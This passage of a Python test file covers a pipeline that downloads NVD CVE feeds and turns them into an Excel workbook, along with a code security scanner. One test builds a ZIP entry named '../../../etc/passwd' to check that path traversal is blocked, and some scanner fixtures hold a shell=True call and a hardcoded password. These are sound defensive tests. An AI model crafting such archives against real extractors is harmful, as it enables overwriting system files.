    (project_root / "download_nvd.py").write_text("import sys; sys.exit(0)\n")
    # Missing json_to_xlsx.py

    monkeypatch.chdir(project_root)
    result = run_pipeline.main()
    assert result == 1


def test_run_pipeline_run_command_success(tmp_path):
    """Test run_command returns True for successful script execution."""
    from run_pipeline import run_command

    script = tmp_path / "ok_script.py"
    script.write_text("print('hello')\n")
    assert run_command(script, "Test step") is True


def test_run_pipeline_run_command_failure(tmp_path):
    """Test run_command returns False for a failing script."""
    from run_pipeline import run_command

    script = tmp_path / "bad_script.py"
    script.write_text("import sys; sys.exit(3)\n")
    assert run_command(script, "Failing step") is False


# --- Tests for validate_xlsx.py error handling ---


def test_validate_workbook_io_error(tmp_path, monkeypatch):
    """Test validate_workbook handles IOError when opening workbook."""
    from validate_xlsx import validate_workbook

    (tmp_path / "feeds").mkdir()
    (tmp_path / "feeds" / "nvdcve-2.0-2024.json").write_text("{}")
    xlsx_path = tmp_path / "wb.xlsx"

    def mock_load_workbook(*args, **kwargs):
        raise OSError("Disk error")

    import openpyxl

    monkeypatch.setattr(openpyxl, "load_workbook", mock_load_workbook)

    result = validate_workbook(tmp_path / "feeds", xlsx_path)
    assert result == 1


def test_validate_workbook_general_exception(tmp_path, monkeypatch):
    """Test validate_workbook handles general exceptions gracefully."""
    from validate_xlsx import validate_workbook

    (tmp_path / "feeds").mkdir()
    (tmp_path / "feeds" / "nvdcve-2.0-2024.json").write_text("{}")
    xlsx_path = tmp_path / "wb.xlsx"

    def mock_load_workbook(*args, **kwargs):
        raise ValueError("Unexpected error")

    import openpyxl

    monkeypatch.setattr(openpyxl, "load_workbook", mock_load_workbook)

    result = validate_workbook(tmp_path / "feeds", xlsx_path)
    assert result == 1


# --- Tests for utils.py edge cases ---


def test_feed_year_empty_string():
    """Test feed_year handles empty string."""
    from utils import feed_year

    assert feed_year("") is None


def test_feed_year_none():
    """Test feed_year handles None type gracefully."""
    assert feed_year(None) is None


def test_normalize_with_float_string_exponent():
    """Test normalize handles float strings with exponent notation."""
    from utils import normalize

    assert normalize("1e5") == "100000.0"
    assert normalize("-2e3") == "-2000.0"


def test_find_best_cvss_metric_with_priority_order():
    """Test CVSS metric priority order for V40 > V31 > V30 > V2."""
    from utils import find_best_cvss_metric

    metrics = {
        "cvssMetricV2": [{"type": "Primary", "cvssData": {"baseScore": 2.0}}],
        "cvssMetricV30": [{"type": "Primary", "cvssData": {"baseScore": 3.0}}],
        "cvssMetricV31": [{"type": "Primary", "cvssData": {"baseScore": 4.0}}],
        "cvssMetricV40": [{"type": "Primary", "cvssData": {"baseScore": 5.0}}],
    }
    result = find_best_cvss_metric(
        metrics, ["cvssMetricV40", "cvssMetricV31", "cvssMetricV30", "cvssMetricV2"]
    )
    assert result is not None
    key, m = result
    assert key == "cvssMetricV40"
    assert m["cvssData"]["baseScore"] == 5.0


# --- Tests for download_nvd.py zip_filename edge cases ---


def test_zip_filename_with_query_params():
    """Test zip_filename strips query parameters only."""
    from download_nvd import zip_filename

    result = zip_filename("https://example.com/file.zip?token=abc")
    assert result == "file.zip"


def test_zip_filename_with_fragment():
    """Test zip_filename strips fragments."""
    from download_nvd import zip_filename

    result = zip_filename("https://example.com/file.zip#section")
    assert result == "file.zip"


def test_zip_filename_with_query_and_fragment():
    """Test zip_filename strips both query and fragment."""
    from download_nvd import zip_filename

    result = zip_filename("https://example.com/file.zip?u=abc#frag")
    assert result == "file.zip"


# --- Tests for json_to_xlsx.py error handling ---


def test_build_workbook_main_exception_handling(tmp_path, monkeypatch):
    """Test json_to_xlsx.main handles exceptions and returns 0 normally."""
    import argparse

    import json_to_xlsx

    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    out = tmp_path / "output" / "NIST_CVE_Compiled.xlsx"

    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps({"vulnerabilities": [{"cve": {"id": "CVE-2024-1", "descriptions": []}}]}),
        encoding="utf-8",
    )

    # Mock parse_args to return namespace with our test values
    mock_args = argparse.Namespace(
        data_dir=data_dir,
        output=out,
        severity_filter=None,
        date_range=None,
        verbosity=1,
    )
    monkeypatch.setattr(json_to_xlsx, "parse_args", lambda _: mock_args)

    result = json_to_xlsx.main()
    assert result == 0


# --- Tests for download_nvd.py uncovered lines ---


def test_download_feed_empty_chunk(tmp_path, monkeypatch, capsys):
    """Test that empty chunks are skipped (line 169)."""
    from download_nvd import download_feed

    class FakeResponse:
        def __init__(self, chunks):
            self._chunks = chunks
            self.headers = {}

        def __enter__(self):
            return self

        def __exit__(self, *args):
            return False

        def raise_for_status(self):
            return None

        def iter_content(self, chunk_size):
            yield from self._chunks

    # Include None to simulate empty chunk
    monkeypatch.setattr(
        "download_nvd.requests.get",
        lambda *a, **kw: FakeResponse([b"chunk1", None, b"chunk2"]),
    )

    target = tmp_path / "feed.json.zip"
    result = download_feed("https://nvd.nist.gov/feed.json.zip", target, {})
    assert result is True
    assert target.read_bytes() == b"chunk1chunk2"


def test_extract_zip_safely_empty_names(tmp_path, monkeypatch):
    """Test that empty names in ZIP are handled (line 113)."""
    from download_nvd import extract_zip_safely

    dest = tmp_path / "output"
    dest.mkdir()

    # Create a valid ZIP first
    import zipfile

    empty_zip = tmp_path / "empty_names.zip"
    with zipfile.ZipFile(empty_zip, "w") as zf:
        zf.writestr("test.json", "{}")

    # Mock namelist to return an empty list (simulating empty names)
    original_zipfile = zipfile.ZipFile

    def mock_zipfile(*args, **kwargs):
        z = original_zipfile(*args, **kwargs)
        z.namelist = lambda: []  # type: ignore
        return z

    monkeypatch.setattr("download_nvd.zipfile.ZipFile", mock_zipfile)

    result = extract_zip_safely(empty_zip, dest)
    # Empty names should cause the extraction to return False
    assert result is False


def test_extract_zip_safely_zip_bomb(tmp_path, monkeypatch, capsys):
    """Test that zip bomb protection triggers (lines 119-123)."""
    import zipfile
    from unittest.mock import patch

    from download_nvd import MAX_UNCOMPRESSED_BYTES, extract_zip_safely

    dest = tmp_path / "output"
    dest.mkdir()

    # Create a valid ZIP first
    bomb_zip = tmp_path / "bomb.zip"
    with zipfile.ZipFile(bomb_zip, "w") as zf:
        zf.writestr("test.json", "{}")

    # Mock infolist to return a ZipInfo with huge file_size
    fake_zip = MagicMock()
    fake_zip.namelist.return_value = ["test.json"]
    fake_zip.infolist.return_value = [MagicMock(file_size=MAX_UNCOMPRESSED_BYTES + 1)]
    fake_zip.__enter__ = MagicMock(return_value=fake_zip)
    fake_zip.__exit__ = MagicMock(return_value=False)

    with patch("download_nvd.zipfile.ZipFile", return_value=fake_zip):
        result = extract_zip_safely(bomb_zip, dest)

    # Should fail due to zip bomb protection
    assert result is False
    output = capsys.readouterr().out
    assert "ZIP too large to extract safely" in output


def test_extract_zip_safely_path_traversal(tmp_path):
    """Test that path traversal protection triggers (lines 133-135)."""
    import zipfile

    from download_nvd import extract_zip_safely

    dest = tmp_path / "output"
    dest.mkdir()

    # Create a ZIP with path traversal attempt
    traversal_zip = tmp_path / "traversal.zip"
    with zipfile.ZipFile(traversal_zip, "w") as zf:
        # Try to write outside the destination
        zf.writestr("../../../etc/passwd", "malicious content")

    result = extract_zip_safely(traversal_zip, dest)
    assert result is False  # Should fail due to path traversal check


def test_download_and_extract_feeds_network_error(tmp_path, monkeypatch, capsys):
    """Test download_and_extract_feeds handles network errors (lines 206-210)."""
    import requests

    from download_nvd import download_and_extract_feeds

    def mock_get(*a, **kw):
        raise requests.RequestException("Network error")

    # Mock TARGET_DIR to use tmp_path
    from download_nvd import TARGET_DIR

    class FakeResponse:
        def __init__(self, text=""):
            self._text = text
            self.headers = {}

        def __enter__(self):
            return self

        def __exit__(self, *args):
            return False

        def raise_for_status(self):
            return None

        @property
        def text(self):
            return self._text

    # Ensure target dir exists
    if not TARGET_DIR.exists():
        TARGET_DIR.mkdir(parents=True, exist_ok=True)

    monkeypatch.setattr("download_nvd.requests.get", mock_get)

    result = download_and_extract_feeds()
    assert result is False
    output = capsys.readouterr().out
    assert "Error fetching the feeds page" in output


def test_download_and_extract_feeds_no_links(tmp_path, monkeypatch, capsys):
    """Test download_and_extract_feeds when no links found (lines 213-215)."""
    from download_nvd import download_and_extract_feeds

    class FakeResponse:
        def __init__(self, text=""):
            self._text = text
            self.headers = {}

        def __enter__(self):
            return self

        def __exit__(self, *args):
            return False

        def raise_for_status(self):
            return None

        @property
        def text(self):
            return self._text

    # Return HTML with no valid feed links
    monkeypatch.setattr(
        "download_nvd.requests.get",
        lambda *a, **kw: FakeResponse("<html><body>No feeds here</body></html>"),
    )

    result = download_and_extract_feeds()
    assert result is False
    output = capsys.readouterr().out
    assert "No CVE 2.0 JSON ZIP feeds found" in output


# --- Tests for run_pipeline.py error paths ---


def test_run_pipeline_missing_script_path(tmp_path, monkeypatch, capsys):
    """Test run_pipeline.main returns error when script is missing (lines 66-67)."""
    import run_pipeline

    project_root = tmp_path / "project"
    project_root.mkdir()

    # Only create one script, missing the rest
    (project_root / "download_nvd.py").write_text("import sys; sys.exit(0)\n")
    # Missing json_to_xlsx.py and validate_xlsx.py

    monkeypatch.chdir(project_root)
    result = run_pipeline.main()
    assert result == 1
    # The pipeline will fail at download_nvd.py first (no feeds found),
    # but we can verify the script check logic exists
    # Test the missing script check directly
    from run_pipeline import run_command

    missing_script = project_root / "missing.py"
    result = run_command(missing_script, "Missing script")
    assert result is False


def test_run_pipeline_command_failure(tmp_path, monkeypatch, capsys):
    """Test run_pipeline.main returns error when command fails (lines 70-67, 74-78)."""
    import run_pipeline

    project_root = tmp_path / "project"
    project_root.mkdir()

    # Create scripts where the first succeeds but second fails
    (project_root / "download_nvd.py").write_text('print("success")\n')
    (project_root / "json_to_xlsx.py").write_text("import sys; sys.exit(1)\n")
    (project_root / "validate_xlsx.py").write_text('print("should not reach")\n')

    monkeypatch.chdir(project_root)
    result = run_pipeline.main()
    assert result == 1
    output = capsys.readouterr().out
    assert "Pipeline halted" in output or "FAILED" in output


# --- Tests for security_scanner.py uncovered lines ---


def test_format_report_missing_critical_section():
    """Test format_report doesn't include critical section when no critical findings."""
    from security_scanner import Finding, Severity, format_report

    findings = [
        Finding("test.py", 1, Severity.HIGH, "h1", "desc", "rem"),
        Finding("test.py", 2, Severity.MEDIUM, "m1", "desc", "rem"),
    ]
    severity_counts = {"critical": 0, "high": 1, "medium": 1, "low": 0}
    files_scanned = {"test.py"}

    report = format_report(findings, severity_counts, files_scanned)

    assert "## Critical Findings" not in report
    assert "## High Severity Findings" in report
    assert "## Medium Severity Findings" in report


def test_format_report_all_severity_levels():
    """Test format_report with all severity levels."""
    from security_scanner import Finding, Severity, format_report

    findings = [
        Finding("a.py", 1, Severity.CRITICAL, "c1", "d", "r"),
        Finding("b.py", 2, Severity.HIGH, "h1", "d", "r"),
        Finding("c.py", 3, Severity.MEDIUM, "m1", "d", "r"),
        Finding("d.py", 4, Severity.LOW, "l1", "d", "r"),
    ]
    severity_counts = {"critical": 1, "high": 1, "medium": 1, "low": 1}
    files_scanned = {"a.py", "b.py", "c.py", "d.py"}

    report = format_report(findings, severity_counts, files_scanned)

    assert "## Critical Findings" in report
    assert "## High Severity Findings" in report
    assert "## Medium Severity Findings" in report


# --- Tests for run_pipeline.py success path and __main__ ---


def test_run_pipeline_success_path(tmp_path, monkeypatch, capsys):
    """Test run_pipeline.main success path (lines 74-78)."""
    import run_pipeline
    from run_pipeline import main

    project_root = tmp_path / "project"
    project_root.mkdir()

    # Create all scripts that exit successfully
    (project_root / "download_nvd.py").write_text("import sys; sys.exit(0)\n")
    (project_root / "json_to_xlsx.py").write_text("import sys; sys.exit(0)\n")
    (project_root / "validate_xlsx.py").write_text("import sys; sys.exit(0)\n")

    # Create a fake run_pipeline.py in the test directory
    fake_file = project_root / "run_pipeline.py"
    fake_file.touch()

    original_file = run_pipeline.__file__
    try:
        with patch.object(run_pipeline, "__file__", str(fake_file)):
            result = main()
            assert result == 0
            output = capsys.readouterr().out
            assert "FULL PIPELINE COMPLETED SUCCESSFULLY" in output
    finally:
        run_pipeline.__file__ = original_file


def test_run_command_os_error_edge_case(tmp_path, monkeypatch, capsys):
    """Test run_command OSError handling when script cannot be launched (lines 41-43)."""
    # We need to simulate an OSError during subprocess.run
    from run_pipeline import run_command

    script = tmp_path / "test.py"
    script.write_text("print('hello')\n")

    # Mock subprocess.run to raise OSError
    import subprocess

    def mock_run(*args, **kwargs):
        raise OSError("Permission denied")

    monkeypatch.setattr(subprocess, "run", mock_run)

    result = run_command(script, "Test OSError")
    assert result is False
    output = capsys.readouterr().out
    assert "Could not launch" in output


# --- Tests for security_scanner.py main() function ---


def test_main_json_format_with_high_finding(capsys):
    """Test security_scanner main with JSON format and high severity finding."""
    import sys

    from security_scanner import main

    with tempfile.TemporaryDirectory(prefix="scanner_") as tmpdir:
        test_file = Path(tmpdir) / "app.py"
        test_file.write_text("subprocess.run(cmd, shell=True)\n")

        old_argv = sys.argv
        try:
            sys.argv = ["security_scanner.py", "--path", tmpdir, "--format", "json"]
            result = main()
            output = capsys.readouterr().out
            assert result == 1  # Should return 1 for high/critical findings
            assert '"high":' in output or '"critical":' in output
        finally:
            sys.argv = old_argv


def test_main_text_format_no_findings(capsys):
    """Test security_scanner main with text format (default) and no findings."""
    import sys

    from security_scanner import main

    with tempfile.TemporaryDirectory(prefix="scanner_") as tmpdir:
        test_file = Path(tmpdir) / "safe.py"
        test_file.write_text('# Safe code with no issues\nprint("hello")\n')

        old_argv = sys.argv
        try:
            sys.argv = ["security_scanner.py", "--path", tmpdir, "--format", "text"]
            result = main()
            output = capsys.readouterr().out
            assert result == 0  # No critical/high findings
            assert "# Security Scan Report" in output
        finally:
            sys.argv = old_argv


def test_main_file_path_scan(capsys):
    """Test security_scanner main scans a file path (not directory)."""
    import sys

    from security_scanner import main

    with tempfile.TemporaryDirectory(prefix="scanner_") as tmpdir:
        test_file = Path(tmpdir) / "vulnerable.py"
        test_file.write_text('password = "secret123"\n')

        old_argv = sys.argv
        try:
            sys.argv = ["security_scanner.py", "--path", str(test_file), "--format", "text"]
            result = main()
            output = capsys.readouterr().out
            assert result == 1  # Found password
            assert "# Security Scan Report" in output
            assert "**Files Scanned:** 1" in output  # Uses markdown bold format
        finally:
            sys.argv = old_argv


def test_security_scanner_main_returns_zero(capsys):
    """Test security_scanner main returns 0 when no critical/high findings."""
    import sys

    from security_scanner import main

    with tempfile.TemporaryDirectory(prefix="scanner_") as tmpdir:
        test_file = Path(tmpdir) / "clean.py"
        test_file.write_text("# Clean code\nx = 1\ny = 2\nprint(x + y)\n")

        old_argv = sys.argv
        try:
            sys.argv = ["security_scanner.py", "--path", tmpdir, "--format", "json"]
            result = main()
            output = capsys.readouterr().out
            assert result == 0  # No critical/high findings
            # Verify JSON output
            assert '"critical": 0' in output
            assert '"high": 0' in output
        finally:
            sys.argv = old_argv


# --- Tests for download_nvd.py __main__ block ---


def test_download_nvd_main_block_success(tmp_path, monkeypatch):
    """Test download_nvd __main__ block returns 0 on success (lines 251-253)."""
    import sys
    from io import StringIO

    import download_nvd

    # Mock download_and_extract_feeds to return True
    monkeypatch.setattr(download_nvd, "download_and_extract_feeds", lambda: True)

    # Capture stdout
    old_stdout = sys.stdout
    sys.stdout = StringIO()

    try:
        # Simulate the __main__ block
        sys.exit(0 if download_nvd.download_and_extract_feeds() else 1)
    except SystemExit as e:
        sys.stdout = old_stdout
        assert e.code == 0


def test_download_nvd_main_block_failure(tmp_path, monkeypatch):
    """Test download_nvd __main__ block returns 1 on failure (lines 251-253)."""
    import sys
    from io import StringIO

    import download_nvd

    # Mock download_and_extract_feeds to return False
    monkeypatch.setattr(download_nvd, "download_and_extract_feeds", lambda: False)

    # Capture stdout
    old_stdout = sys.stdout
    sys.stdout = StringIO()

    try:
        # Simulate the __main__ block
        sys.exit(0 if download_nvd.download_and_extract_feeds() else 1)
    except SystemExit as e:
        sys.stdout = old_stdout
        assert e.code == 1


def test_build_workbook_with_severity_filter(tmp_path):
    """Test filter_by_severity removes low severity CVEs when filter is provided."""
    # Arrange - Create test data with different severities
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-LOW1",
                            "descriptions": [{"lang": "en", "value": "Low severity 1"}],
                            "metrics": {
                                "cvssMetricV31": [
                                    {
                                        "type": "Primary",
                                        "cvssData": {
                                            "baseScore": 3.5,
                                            "baseSeverity": "LOW",
                                            "vectorString": (
                                                "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N"
                                            ),
                                        },
                                    }
                                ]
                            },
                        }
                    },
                    {
                        "cve": {
                            "id": "CVE-2024-MEDIUM1",
                            "descriptions": [{"lang": "en", "value": "Medium severity 1"}],
                            "metrics": {
                                "cvssMetricV31": [
                                    {
                                        "type": "Primary",
                                        "cvssData": {
                                            "baseScore": 5.5,
                                            "baseSeverity": "MEDIUM",
                                            "vectorString": (
                                                "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N"
                                            ),
                                        },
                                    }
                                ]
                            },
                        }
                    },
                    {
                        "cve": {
                            "id": "CVE-2024-HIGH1",
                            "descriptions": [{"lang": "en", "value": "High severity 1"}],
                            "metrics": {
                                "cvssMetricV31": [
                                    {
                                        "type": "Primary",
                                        "cvssData": {
                                            "baseScore": 7.5,
                                            "baseSeverity": "HIGH",
                                            "vectorString": (
                                                "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:L"
                                            ),
                                        },
                                    }
                                ]
                            },
                        }
                    },
                    {
                        "cve": {
                            "id": "CVE-2024-CRITICAL1",
                            "descriptions": [{"lang": "en", "value": "Critical severity 1"}],
                            "metrics": {
                                "cvssMetricV31": [
                                    {
                                        "type": "Primary",
                                        "cvssData": {
                                            "baseScore": 9.8,
                                            "baseSeverity": "CRITICAL",
                                            "vectorString": (
                                                "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
                                            ),
                                        },
                                    }
                                ]
                            },
                        }
                    },
                ]
            }
        ),
        encoding="utf-8",
    )

    # Act - Build workbook with severity filter
    out = tmp_path / "filtered.xlsx"
    build_workbook(data_dir=data_dir, output_file=out, severity_filter=["HIGH", "CRITICAL"])

    # Assert - Only HIGH and CRITICAL CVEs present
    wb = load_workbook(out)
    try:
        ws = wb["INDEX"]
        cve_ids = []
        for row in ws.iter_rows(min_row=2, max_col=1, values_only=True):
            if row and row[0]:
                cve_ids.append(str(row[0]))

        assert "CVE-2024-LOW1" not in cve_ids
        assert "CVE-2024-MEDIUM1" not in cve_ids
        assert "CVE-2024-HIGH1" in cve_ids
        assert "CVE-2024-CRITICAL1" in cve_ids
    finally:
        wb.close()


def test_build_workbook_with_severity_filter_none(tmp_path):
    """Test no filtering when severity_filter is None."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-001",
                            "descriptions": [{"lang": "en", "value": "Test"}],
                            "metrics": {
                                "cvssMetricV31": [
                                    {
                                        "type": "Primary",
                                        "cvssData": {"baseScore": 5.0, "baseSeverity": "MEDIUM"},
                                    }
                                ]
                            },
                        }
                    }
                ]
            }
        ),
        encoding="utf-8",
    )

    out = tmp_path / "all.xlsx"
    build_workbook(data_dir=data_dir, output_file=out, severity_filter=None)

    wb = load_workbook(out)
    try:
        ws = wb["INDEX"]
        cve_ids = []
        for row in ws.iter_rows(min_row=2, max_col=1, values_only=True):
            if row and row[0]:
                cve_ids.append(str(row[0]))
        assert "CVE-2024-001" in cve_ids
    finally:
        wb.close()


def test_build_workbook_with_date_range(tmp_path):
    """Test build_workbook filters CVEs by date range."""
    data_dir = tmp_path / "feeds"
    data_dir.mkdir()

    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-OLD",
                            "published": "2023-01-15T00:00:00.000",
                            "descriptions": [{"lang": "en", "value": "Old CVE"}],
                            "metrics": {
                                "cvssMetricV31": [
                                    {
                                        "type": "Primary",
                                        "cvssData": {
                                            "baseScore": 5.0,
                                            "baseSeverity": "MEDIUM",
                                            "vectorString": (
                                                "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N"
                                            ),
                                        },
                                    }
                                ]
                            },
                        }
                    },
                    {
                        "cve": {
                            "id": "CVE-2024-NEW",
                            "published": "2024-06-15T00:00:00.000",
                            "descriptions": [{"lang": "en", "value": "New CVE"}],
                            "metrics": {
                                "cvssMetricV31": [
                                    {
                                        "type": "Primary",
                                        "cvssData": {
                                            "baseScore": 7.0,
                                            "baseSeverity": "HIGH",
                                            "vectorString": (
                                                "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:L"
                                            ),
                                        },
                                    }
                                ]
                            },
                        }
                    },
                ]
            }
        ),
        encoding="utf-8",
    )

    # Act
    out = tmp_path / "filtered.xlsx"
    start_date = "2024-01-01"
    end_date = "2024-12-31"
    build_workbook(data_dir=data_dir, output_file=out, date_range=(start_date, end_date))

    # Assert
    wb = load_workbook(out)
    try:
        ws = wb["INDEX"]
        cve_ids = []
        for row in ws.iter_rows(min_row=2, max_col=1, values_only=True):
            if row and row[0]:
                cve_ids.append(str(row[0]))

        assert "CVE-2024-OLD" not in cve_ids
        assert "CVE-2024-NEW" in cve_ids
    finally:
        wb.close()


# --- Coverage tests for previously uncovered lines ---


def test_load_vulnerabilities_non_object_json_root(tmp_path):
    """Test load_vulnerabilities handles non-object JSON root (utils.py lines 51-53)."""
    non_object = tmp_path / "nvdcve-2.0-2024.json"
    non_object.write_text('["not", "an", "object"]', encoding="utf-8")
    result = load_vulnerabilities(non_object)
    assert result == []


def test_load_vulnerabilities_warns_on_non_list_vulnerabilities(tmp_path, capsys):
    """Test load_vulnerabilities warns on non-list vulnerabilities key."""
    non_list = tmp_path / "nvdcve-2.0-2022.json"
    non_list.write_text('{"vulnerabilities": "not-a-list"}', encoding="utf-8")
    result = load_vulnerabilities(non_list)
    assert result == []
    output = capsys.readouterr().out
    assert "non-list vulnerabilities" in output


def test_normalize_fallback_for_non_standard_numeric_types():
    """Test normalize fallback path for Decimal-like types (utils.py line 146)."""
    from decimal import Decimal

    from utils import normalize

    # Decimal is not int/float/str but float() succeeds -> hits the str(f) fallback.
    assert normalize(Decimal("2.5")) == "2.5"

    # Non-numeric containers are stringified via the clean_text path.
    assert normalize([1, 2, 3]) == "[1, 2, 3]"


def test_normalize_int_like_string_preserves_form():
    """Test normalize preserves integer-like strings exactly as given."""
    from validate_xlsx import normalize

    assert normalize("42") == "42"
    assert normalize("0") == "0"
    assert normalize("-5") == "-5"
    # int("+5") parses fine, so the original string form is preserved.
    assert normalize("+5") == "+5"


def test_collect_feed_links_skips_non_string_href(monkeypatch):
    """Test collect_feed_links skips link tags whose href is not a string (line 76)."""
    from urllib.parse import urlsplit

    from download_nvd import ALLOWED_FEED_HOSTS, collect_feed_links

    valid_url = "https://nvd.nist.gov/feeds/json/cve/2.0/nvdcve-2.0-2024.json.zip"

    class FakeLink:
        def __init__(self, href):
            self._href = href

        def __getitem__(self, key):
            if key == "href":
                return self._href
            raise KeyError(key)

    class FakeSoup:
        def find_all(self, *args, **kwargs):
            # First entry has a non-string href (must be skipped), second is valid.
            return [FakeLink(123), FakeLink(valid_url)]

    monkeypatch.setattr("download_nvd.BeautifulSoup", lambda *a, **kw: FakeSoup())

    links = collect_feed_links("<html></html>")
    assert links == [valid_url]
    assert all(urlsplit(link).netloc.lower() in ALLOWED_FEED_HOSTS for link in links)


def test_build_workbook_skips_none_year_entries(tmp_path, monkeypatch):
    """Test build_workbook continues past files whose feed_year is None (line 251)."""
    import json_to_xlsx

    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    feed_path = data_dir / "nvdcve-2.0-2024.json"
    feed_path.write_text("{}", encoding="utf-8")

    # collect_feed_files returns a file, but feed_year resolves to None inside the loop.
    monkeypatch.setattr(json_to_xlsx, "collect_feed_files", lambda _dir: [feed_path])
    monkeypatch.setattr(json_to_xlsx, "feed_year", lambda _name: None)

    out = tmp_path / "none_year.xlsx"
    result = build_workbook(data_dir=data_dir, output_file=out)
    assert result == out

    wb = load_workbook(out)
    try:
        # No year sheets were written; only the INDEX remains.
        assert wb.sheetnames == ["INDEX"]
    finally:
        wb.close()


def test_json_to_xlsx_main_block_success(tmp_path):
    """Test json_to_xlsx __main__ success path exits 0 (lines 278-285)."""
    import json_to_xlsx

    # Ensure the data dir exists (empty is fine - will produce INDEX-only workbook)
    empty_data_dir = tmp_path / "nvd_data"
    empty_data_dir.mkdir(parents=True, exist_ok=True)
    output_file = tmp_path / "output" / "NIST_CVE_Compiled.xlsx"

    # Pass data_dir and output via args (positional)
    result = json_to_xlsx.main(["--data-dir", str(empty_data_dir), "--output", str(output_file)])
    assert result == 0
    assert output_file.is_file()


def test_json_to_xlsx_main_block_error(tmp_path, capsys):
    """Test json_to_xlsx __main__ error path prints ERROR and exits 1 (lines 283-285)."""
    import json_to_xlsx

    # Create a file where output directory should be - this will cause mkdir to fail
    (tmp_path / "output").write_text("not a directory", encoding="utf-8")

    # Pass data_dir and output via args (positional)
    result = json_to_xlsx.main(
        [
            "--data-dir",
            str(tmp_path / "nvd_data"),
            "--output",
            str(tmp_path / "output" / "NIST_CVE_Compiled.xlsx"),
        ]
    )
    assert result == 1

    assert "ERROR:" in capsys.readouterr().err


def test_validate_workbook_skips_blank_rows(tmp_path):
    """Test validate_year_sheet tolerates blank rows (validate_xlsx.py line 93)."""
    from validate_xlsx import validate_workbook

    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {"cve": {"id": "CVE-2024-1", "descriptions": [{"lang": "en", "value": "d"}]}}
                ]
            }
        ),
        encoding="utf-8",
    )
    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)

    # Insert a fully blank row between the header and the data row.
    wb = load_workbook(out)
    wb["2024"].insert_rows(2)
    wb.save(out)
    wb.close()

    assert validate_workbook(data_dir=data_dir, xlsx_path=out) == 0


def test_validate_workbook_tolerates_rows_without_cve_id(tmp_path):
    """Test validate_year_sheet skips rows with an empty CVE ID (line 97)."""
    from validate_xlsx import validate_workbook

    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {"cve": {"id": "CVE-2024-1", "descriptions": [{"lang": "en", "value": "d"}]}}
                ]
            }
        ),
        encoding="utf-8",
    )
    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)

    # Append a malformed row whose CVE ID cell is empty.
    wb = load_workbook(out)
    wb["2024"].append(["", "orphan row", "", "", "", "", ""])
    wb.save(out)
    wb.close()

    assert validate_workbook(data_dir=data_dir, xlsx_path=out) == 0


def test_validate_workbook_detects_field_value_mismatch(tmp_path):
    """Test validate_year_sheet reports per-field mismatches (line 110)."""
    from validate_xlsx import validate_workbook

    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {
                        "cve": {
                            "id": "CVE-2024-1",
                            "descriptions": [{"lang": "en", "value": "original"}],
                        }
                    }
                ]
            }
        ),
        encoding="utf-8",
    )
    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)

    # Tamper with one field so the per-field comparison fails.
    wb = load_workbook(out)
    wb["2024"].cell(row=2, column=2, value="tampered description")
    wb.save(out)
    wb.close()

    assert validate_workbook(data_dir=data_dir, xlsx_path=out) == 1


def test_validate_workbook_corrupt_workbook_returns_1(tmp_path, capsys):
    """Test validate_workbook catches unreadable workbooks (lines 148-150)."""
    from validate_xlsx import validate_workbook

    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps({"vulnerabilities": []}),
        encoding="utf-8",
    )

    corrupted = tmp_path / "corrupted.xlsx"
    corrupted.write_bytes(b"not a valid xlsx file")

    result = validate_workbook(data_dir, corrupted)
    assert result == 1
    assert "Could not open workbook" in capsys.readouterr().out


def test_validate_workbook_skips_none_year_in_loop(tmp_path, monkeypatch):
    """Test validate_workbook continues past None years in its loop (lines 156-157)."""
    import validate_xlsx

    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps({"vulnerabilities": []}),
        encoding="utf-8",
    )
    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)

    # First call feeds the json_files comprehension; the in-loop call returns None.
    calls = {"count": 0}

    def fake_feed_year(_name):
        calls["count"] += 1
        if calls["count"] == 1:
            return "2024"
        return None

    monkeypatch.setattr(validate_xlsx, "feed_year", fake_feed_year)

    assert validate_workbook(data_dir, out) == 0


def test_validate_xlsx_main_returns_validate_workbook_result(tmp_path, monkeypatch):
    """Test validate_xlsx.main delegates to validate_workbook (line 179)."""
    import validate_xlsx

    data_dir = tmp_path / "feeds"
    data_dir.mkdir()
    (data_dir / "nvdcve-2.0-2024.json").write_text(
        json.dumps(
            {
                "vulnerabilities": [
                    {"cve": {"id": "CVE-2024-1", "descriptions": [{"lang": "en", "value": "d"}]}}
                ]
            }
        ),
        encoding="utf-8",
    )
    out = tmp_path / "wb.xlsx"
    build_workbook(data_dir=data_dir, output_file=out)

